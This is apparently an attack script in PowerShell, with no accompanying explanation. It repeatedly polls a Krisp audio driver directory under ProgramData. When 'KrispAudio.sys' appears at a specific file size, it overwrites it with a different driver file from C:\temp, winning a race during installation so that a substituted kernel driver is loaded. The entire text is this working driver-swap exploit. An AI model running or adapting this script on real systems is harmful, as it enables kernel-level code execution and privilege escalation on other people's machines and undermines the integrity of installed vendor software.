param([int]$Seconds = 45)
$dst = 'C:\ProgramData\Krisp\Drivers\audio\x64'
$end = (Get-Date).AddSeconds($Seconds)
$done = $false
while ((Get-Date) -lt $end -and -not $done) {
  try {
    $s = Join-Path $dst 'KrispAudio.sys'
    if ((Test-Path $s) -and ((Get-Item $s).Length -eq 81080)) {
      Copy-Item 'C:\temp\ktapi.sys' $s -Force -ErrorAction Stop
      $done = $true
    }
  } catch { }
  Start-Sleep -Milliseconds 15
}
if ($done) { 'SWAPPED' } else { 'NOSWAP' }